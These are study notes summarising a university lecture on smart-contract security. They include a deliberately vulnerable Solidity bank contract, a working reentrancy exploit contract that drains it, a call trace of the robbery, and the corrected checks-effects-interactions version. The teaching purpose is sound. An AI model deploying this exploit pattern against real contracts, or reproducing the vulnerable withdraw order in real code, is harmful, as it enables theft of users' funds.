# Security: How Contracts Get Robbed

**Blockchain · Week 11 · 1:09:59 · Jalolliddin Yusupov**
Transcript: [txt](../../vod/week11%20-%20Security%20-%20How%20Contracts%20Get%20Robbed.txt) · Subtitles: [srt](../../vod/week11%20-%20Security%20-%20How%20Contracts%20Get%20Robbed.srt)
Slides: [pdf](../../slides/week11%20-%20Security%20-%20How%20Contracts%20Get%20Robbed%20(slides).pdf) · Slide summary: [md](../week11%20-%20Security%20-%20How%20Contracts%20Get%20Robbed%20(slides).md) · Homework 3: [README](../../../homework/hw3/README.md) · Source files: [`resources/week11 - Security source/`](../../../resources/week11%20-%20Security%20source/)

**Lecture 14: a 13-line bank emptied in one transaction.** It covers `payable` / `msg.value`, ClassBank (check, pay, write),
the Thief's `receive()` and **reentrancy** (the DAO, 2016), the one-line repair (**checks-effects-interactions**), overflow
before Solidity 0.8.0, five defences, Bybit (2025), send/approve/sign and **permit**, and **proxies**.

---

## 🥚 Hidden messages and small print

- **No easter egg.** He jokes that this is "a very strange course" because it teaches how to rob a bank [06:06].
- **Term Project I** [00:20]: most of you have submitted; he still has to check them.
- **Homework 3** [00:28]: to be released "tomorrow". You get **one week**, and it's "a big one again, for 10%". At [38:33] he says
  "we'll have it also in the homework, so please practise", and at [1:08:46] "maybe in the homework I will ask to do something
  similar". That is HW3 Part B: the same ClassBank + Thief with your own numbers.
- **Quiz** [01:25]: "should be finalized" (no date given).
- **Term Project II announced** [00:46–05:43]. This is the first time he talks about it:
  - It replaces the **final exam**. Teams come from an eClass **poll with 36 teams of 6–8 students**. "It means I have to
    have **36 Zoom calls**", so the presentations are online calls.
  - Topic not given yet: "probably on **Monday or Tuesday** I will tell you what the project is." Deadline "quite far,
    two weeks, three weeks".
  - If you don't join a team you get **assigned at random**. You can **switch teams** later, but agree it with your new teammates.
    He put himself in **team 16** to test the poll.
  - He'll enable the poll's **chat** after the video. He has never used it, so tell him if it doesn't work.
  - **Presentation meeting probably in week 16, close to the holidays.** He will ask questions and **ask each member what
    they contributed**. Lazy members "will not affect the whole group", but **a member who can't answer has their grade
    deducted**.
  - The work: some coding, some designing, a presentation and "some small documentation". The point is working with classmates.
  - (The handout, posted later, confirms this: personal zero for absence or no own transaction, he picks who answers. See
    [Term Project II](../../../homework/term-project-2/README.md).)
- **Solution files are on eClass** [24:47]: he uploaded the Tokens code and this lecture's code (ClassBank, ClassBankFixed,
  Thief). Download them and run them yourself.
- **"Remember this"** [54:42]: **good code is necessary, but it is not enough.** Bybit lost about $1.5 B with no bug.
- **His own end-of-lecture test** [1:08:38]: can you read a `withdraw` and say **whether it pays before it writes**? Can you read
  a wallet request and say whether it's a **send, an approval or a signature**?
- **Asides**: Remix loads slowly, maybe because "300 students" are using it [28:40]. ETH is falling: it was ~3,000 in "the good
  old days", now near 2,000 [29:10]. Black Friday is coming, which is when people make hurried transactions [1:03:44].
- **Next lecture** [1:09:33]: the audio is garbled ("DriveBMA"). The slides announce **contracts that trade with each other**,
  which turned out to be **dApps and DeFi** ([Part 1](week12%20-%20dApps%20and%20DeFi.md)).
- ⚠️ **Misstatements:**
  - [25:25] "attack is payable. **Payable means that it can send** the Ethereums." Wrong: `payable` means the function can
    **receive** ETH. `attack()` receives the 1 ETH from Account 3 and forwards it to the bank.
  - [15:59] "don't interact with functions that are not payable if you want to send some money **or get some money**." Only
    **sending** ETH (Value > 0) to a non-payable function fails. `withdraw` isn't payable, and it still pays you out.
  - [17:12] He calls check → **pay** → write "the very famous steps". That is the **broken** order. The famous pattern is the
    repaired one, check → **write** → pay (§10).
  - [25:52] The Thief re-enters "if the balance of the bank was **higher than** one ether". The code says `>= 1 ether`.
  - [1:07:55] "**USDT's** program pointer… instead, USDT uses pause." He means **USDC** uses a pointer (proxy) and **USDT**
    uses `pause()`, as on the slide.
  - Bybit [56:54, 57:33]: "roughly one and a half billion" and then "approximately 1 billion, which is 400,000 ETH, along with
    other coins". These aren't contradictory: ~400,000 ETH plus other tokens (staked-ETH variants) made up the ~$1.5 B total.
  - ⚠️ BeautyChain [49:19]: he tells it as a subtraction gone wrong (250 − 1,000). The real BEC bug (CVE-2018-10299,
    `batchTransfer`) was a **multiplication** overflow. The lesson is the same: unchecked arithmetic before 0.8.0.
  - The demo numbers don't match the slides 1:1. See §6.

### For Homework 3 Part B: what he actually shows

The handout points here twice. **B.1:** "the editor tab with your ID (same way I showed in my recorded Lecture)". **B.4:** "you can
use same format of drawing I showed in my slides". From the audio (the screen itself isn't in the transcript):

- **The B.1 screenshot** [30:23–32:13]: in Remix VM he **compiles and deploys ClassBank**, deposits **5 ETH from Account 1** and
  **3 ETH from Account 2**, then reads `balanceOf` for Account 2 (3) and Account 1 (5). He reads the **vault from the deployed
  ClassBank card's Balance line** ("the vault of that bank will have balance of five", later "Now it has eight" [35:09]). He
  notes the contract itself has no function that returns the vault: "from the contract, no, but from the accounts I can see".
  So the screenshot to copy is: **ClassBank card with Balance = vault, one `balanceOf` answer showing, and the editor
  tab visible**. His tab is the lecture file `L14_1_ClassBank.sol`. Yours must be `<StudentID>_ClassBank.sol`.
- **B.2:** the Thief is deployed **from Account 3** with the **bank's address in the box next to Deploy** [27:41, 32:44], then
  `attack` with Value **1 ETH** [32:59]. He compares the Balance of both cards before and after [36:07–36:25].
- **B.3:** Account 1's `withdraw` after the robbery gives an **error** [37:30]. The bank answers "payment failed" [41:21]. The exact
  reason string on the slide is `ClassBank: payment failed`.
- **B.4, the drawing format** [39:00–40:44]: the "Robbery, Call by Call" slide, read **from the outside in**. "Each box is a
  function that has started and not yet finished." Each `withdraw` box sits inside the `receive()` that called it, so it
  "looks like a recursion, but it's not actually a recursion". Each box shows what check ① reads (the Thief's row, still 1)
  and the vault going 9 → 8 → 7 → 6 … → 0. Only at the very end does line ③ run in every box and write 0. §7 has it written out.

## 1. Why a contract is an easy target [05:43]

- **To rob a bank** you need a mask, a fast car and a lot of luck. **To rob a contract you only need to read it.** The code is
  public, the money sits inside, anyone may call public functions as often as they like, and no policeman can take a block back.
- **The DAO recap** [08:10]: block **1,920,000**, where Ethereum changed its own rules to return the money. The DAO was a fund that was
  only a program, with **11,000+** people in it; **3.6 M ETH** moved out. **Days before the attack, developers wrote in public
  that the code could be called again before it had finished.** But the fund was full, and nobody can stop a running contract.
- **Four facts** [09:46]:

| | A bank | A contract |
|---|---|---|
| Who reads the code? | only staff | **everybody**: bytecode in the state, source usually on Etherscan |
| Where is the money? | behind the software | **inside the contract** |
| Who presses the buttons? | a client, at a counter or app | **any account or contract, thousands of times in one transaction** |
| Undo a mistake? | yes: he once had a Visa payment reversed by his bank | **no**, after finality |

## 2. `payable` and `msg.value` [12:51]

- **`payable`**: this function may receive ETH, like a "cash accepted here" sign at a restaurant. Without it, the call is
  rejected.
- **`msg.value`**: how much wei came with this call. In Remix this is the **Value box "we always left at zero"**.
- First tries [14:40]: Account 1 deposits **5** and Account 2 deposits **3**, so the contract holds **8 ETH**. Sending ETH to the
  non-payable `withdraw` gives **status 0**. It reverts but **still burns gas** (less than a success: 21,162 on the slide).

## 3. ClassBank: a whole bank in 13 lines [16:17]

```solidity
contract ClassBank {
    mapping(address => uint256) public balanceOf;          // the book

    function deposit() public payable {
        balanceOf[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint256 amount = balanceOf[msg.sender];
        require(amount > 0, "ClassBank: nothing to withdraw");   // ① check
        (bool ok, ) = msg.sender.call{value: amount}("");        // ② pay
        require(ok, "ClassBank: payment failed");
        balanceOf[msg.sender] = 0;                               // ③ write
    }
}
```

- **Two things, not one**: the **vault** (the contract's real ETH) and the **book** (`balanceOf`, a *promise* of who may take how much).
- `call{value: amount}("")` is how a contract pays. It returns `ok` (a `bool`). If it's false, the second `require` reverts.
- `withdraw` takes **no amount**, so it always empties your whole row. That's why line ③ sets it to **0** [19:01]. He calls it "a
  dumb function", but it's easy to follow. You could add an amount parameter and subtract only that.
- **Honest run** [20:27]: Acc 1 deposits 5 (vault 5) → Acc 2 deposits 3 (vault **8**) → Acc 1 withdraws (vault **3**) → Acc 1
  withdraws again → **fails, "nothing to withdraw"**, refused by check ①. **After every step, vault = sum of the book.**

## 4. What the bank forgot: paying a contract runs its code [22:01]

- Paying an ordinary account (a key, no code): the ETH arrives, nothing else happens, and the bank goes on to its next line.
- Paying a **contract** runs its **`receive()`**, a special function that runs **every time the contract is paid ETH**, by anyone.
  It runs **in the middle of the bank's function**, and the bank has to wait for it.
- **"Paying is not a quiet step: it hands control to the receiver."**

## 5. The Thief: a customer made of code [24:31]

```solidity
import "./L14_1_ClassBank.sol";

contract Thief {
    ClassBank bank;
    constructor(address bankAddress) { bank = ClassBank(bankAddress); }

    function attack() public payable {
        bank.deposit{value: msg.value}();   // deposit 1 ETH like any customer
        bank.withdraw();                    // ask for it back
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether) {   // the bank's VAULT, not my row
            bank.withdraw();                       // again, before the bank reaches line ③
        }
    }
}
```

- `attack()` on its own is **completely legal**: deposit, then withdraw. The trick is hidden in `receive()`.
- **Nothing is hacked**: no key stolen, no Ethereum rule broken, only public functions called [27:00]. `1 ether` = 10¹⁸ wei.

## 6. Demo in Remix VM [28:08]

1. He uploads the contracts folder, compiles and deploys **ClassBank** [30:23]. Account 1 deposits **5**, Account 2 deposits **3** →
   `balanceOf` reads 3 and 5 [31:35].
2. He deploys **Thief from Account 3** with the bank's address [32:19–32:52]. The Thief file imports the bank file.
3. `attack` with **1 ETH** [32:59]. It seems not to work at first ("I confused earlier" [34:20]), and then the bank is at **0**.
4. **He runs it again** [34:44]: Account 1 deposits 5, Account 2 deposits 3, and the bank card reads **8**. Before the attack the Thief's balance
   reads **10**. He expects "it should be 11", but it shows **19** [36:18]. That's **+9**: the victims' 8 ETH plus its own 1 back. *(The 10 was
   probably left over from the first run in the same session. The audio doesn't make it clear.)*
5. Account 1's `balanceOf` still shows its deposit ("the book reports… you should have this much"), but its `withdraw` → **Error**
   [37:30]. **The book says you have money; the vault is empty.** He compares it to a bank app showing a balance the bank can't pay.

The slides use a cleaner single run (vault 8, Thief 1 → 9, robbery gas 111,356). The idea is the same.

## 7. The robbery, call by call [39:00]

One transaction, `Thief.attack()` with Value 1 ETH. Read from the outside in. Each box has **started and not finished**:

```
Thief.attack()  (Value 1 ETH)
└─ bank.deposit(1 ETH)              vault 9 · book: Thief = 1
└─ bank.withdraw()  #1              ① reads 1 ✓  ② pay 1 → vault 8
   └─ Thief.receive()  vault 8 ≥ 1 ether → bank.withdraw()  #2   ① reads 1 ✓ (row not yet written)  ② pay 1 → vault 7
      └─ Thief.receive()  vault 7 ≥ 1 → bank.withdraw()  #3      ① reads 1 ✓  ② pay 1 → vault 6
         └─ …                                                    … #9: ① reads 1 ✓  ② pay 1 → vault 0
            └─ Thief.receive()  vault 0 < 1 ether → does nothing
         then the boxes close from the inside out: line ③ writes 0, nine times
```

- **Why the check passes every time** [40:16]: the bank never got to save the result. Line ③ of every call is still waiting behind
  its own payment, so the Thief's row stays at 1.
- **9 payments of 1 ETH**: the Thief put in 1 and took **9** [40:55].

**After the attack** [41:21]:

| | Before | After |
|---|---|---|
| vault (ClassBank's ETH) | 8 | **0** |
| ETH held by the Thief contract | 0 | **9** |
| book: Acc 1 · Acc 2 · Thief | 5 · 3 · 0 | 5 · 3 · 0 |
| Acc 1 calls `withdraw` | would get 5 | **fails ("payment failed") and still pays gas** |

**"The promise survived; the money didn't."** Victims only notice later, when they try to withdraw. He adds that in today's AI era,
bugs like this are found easily [42:41].

## 8. Reentrancy, and why the DAO fell [42:50]

- **Reentrancy**: entering a function **again before its first run has finished** [44:29]. It's possible whenever a contract
  hands over control (by paying or calling) **before** updating its own book.
- **The DAO, June 2016**: ~**11 M ETH** inside, the same order (check, pay, write), and about a **third** (3.6 M ETH) left. It **was undone**
  once, by the hard fork. The part of the community that refused to undo it became **Ethereum Classic**.

## 9. The repair: move one line [44:48]

```solidity
function withdraw() public {
    uint256 amount = balanceOf[msg.sender];
    require(amount > 0, "ClassBank: nothing to withdraw");   // ① check
    balanceOf[msg.sender] = 0;                               // ② write   ← moved up
    (bool ok, ) = msg.sender.call{value: amount}("");        // ③ pay
    require(ok, "ClassBank: payment failed");
}
```

- **"First settle your own book, then hand control to anybody else."** Nothing is added and nothing removed. The program size is the same.
- The Thief's second call finds its row already **0**, so check ① stops it. The whole attack reverts and the Thief **still pays gas**.
  Vault stays **8**, Thief gets **0**, and Account 1 gets its **5** back [46:46–47:15].

## 10. Checks-effects-interactions [46:17]

The programmers' name for this order: **check**, then write your own data (the **effects**), and only at the end talk to others
(the **interactions**). **Check → write → pay.**

## 11. A second bug: numbers that wrap around [47:58]

- **Before Solidity 0.8.0**, 250 − 1,000 on an unsigned integer didn't give −750. It quietly became a **78-digit number** (2²⁵⁶ − 750).
- **BeautyChain (BEC), 2018**: attackers created tokens out of nothing, and holders were left with a worthless coin (⚠️ see the small print
  on what kind of overflow it was).
- **Today**: ClassCoin without its `require`, with Account 2 owning 250 and sending 1,000, gives **status 0** and a **Panic** (code 0x11). He compares
  it to "a sort of segmentation fault". Gas is used and nothing changes.
- **Defence**: compile with **0.8.0 or newer**, and use tested libraries.

## 12. How real projects defend themselves [51:20]

**No single wall.** Each defence catches what another misses, and none catches everything:

| Defence | What it can't do |
|---|---|
| **tested library** (OpenZeppelin) | protect the lines you write yourself |
| **audit** (another team reads it line by line) | promise there is no bug: it finds some, never all |
| **testnet first** (weeks on Sepolia) | attract real thieves: "Sepolia has nothing to steal" |
| **bug bounty** | outbid the thief when the vault is very large |
| **pause button** (like USDT's `pause()`) | help unless someone is awake at 2 a.m.; and it's **another key to steal**. A thief with that key can freeze everyone |

## 13. No bug at all: Bybit, 21 Feb 2025 [54:42]

- Everything was done right: a **cold wallet**, a **multisig** (several signers, each with their own key), and no buggy contract.
- The thieves broke into the **website the signers used**. The signers thought they were approving a **routine transfer**, but
  they actually signed a **new program** for the wallet.
- At **14:13:35** the wallet started running the thieves' program. First they swept out a small amount, then **~400,000 ETH**. The wallet was
  empty in **about 2½ minutes** (2 min 36 s on the slide). The total was **~$1.5 B** with the other tokens. Investigators found
  **malicious JavaScript injected** into the signing site.
- **"The wallet protects the key, not your judgement."**

## 14. Three things a wallet asks you to do [58:04]

**Phishing**: tricking the owner into pressing the button themselves, through a fake site, a fake chat or a fake airdrop. **The key is never stolen; the owner is.**

| Request | Gas? | What it can cost you | Read before pressing |
|---|---|---|---|
| **Send** | yes | the amount you see | receiver and amount |
| **Approve** | yes | up to the approved amount, **later** (approve Amazon for $200, lose up to $200) | spender and limit |
| **Sign a message** | **no** | whatever the message says, possibly "all my money" | **every field** |

- **Signing leaves no trace on the chain** until someone uses it. **"The quietest request can be the most expensive."**
- **Permit** [1:00:24]: an approval given by **signature**. The website holds the signed form "like a cheque" and can use it later.
  Messages used to be gibberish; **typed data** (EIP-712) lets a wallet show named fields: **owner, spender, value, deadline**.
  ERC-20 itself doesn't include permit. **USDC has it, USDT doesn't** (read from both bytecodes).

**Habits** [1:02:45]: check the **address bar**; know **which request** it is; know **who the spender** is; **limit** it; when done,
`approve(spender, 0)`; keep **two wallets** (a small hot one for trying things, hardware for savings). And **"whoever hurries you is not your friend:
urgency is the thief's favourite tool"**. Black Friday is his example.

## 15. The keys behind the code: proxies [1:04:28]

- **Proxy**: a small contract that holds the address and the data, and **passes every call to a second contract** holding the program.
  If you change the pointer, the same address runs new code.
- "Code on a blockchain cannot change" is true for **one contract's bytes**, not for what an **address** does. **USDC is a proxy.**
  Programmers do this so they can upgrade.
- **Bybit was exactly this**: the thieves changed the pointer of Bybit's wallet to their own program.
- **Ask of every contract: who holds the key that can change it?** He's wary of proxy contracts; if you must use one, read how it works.

## 16. Checklist: four ways the money leaves [1:06:38]

| How | Our example | Real one | Defence |
|---|---|---|---|
| order of the steps (reentrancy) | ClassBank, 9 ETH | DAO 2016, 3.6 M ETH | check, write, then pay |
| numbers that wrap (overflow) | 250 − 1,000 → Panic | BeautyChain 2018 | compiler ≥ 0.8.0; tested libraries |
| the owner signs (phishing, permit) | unlimited approve; a signed form | Bybit 2025, gone in ~2 min | read the request, limit it, take it back |
| the key behind the code (owner, proxy, admin) | USDC's pointer, USDT's pause | Bybit's wallet program replaced | know who holds the key; several signers; a second look |

**Wrap-up** [1:08:52]: code holds ETH through `payable`. It's robbed when it **pays before it writes**. You defend it with check → write → pay. Even
when the code is right, **read what you sign**. And **whoever holds the proxy key can change the program**.

---

**Next: contracts that trade with each other**, which became [dApps and DeFi](week12%20-%20dApps%20and%20DeFi.md). Right after
the video, he opened the Term Project II team poll [1:09:40].
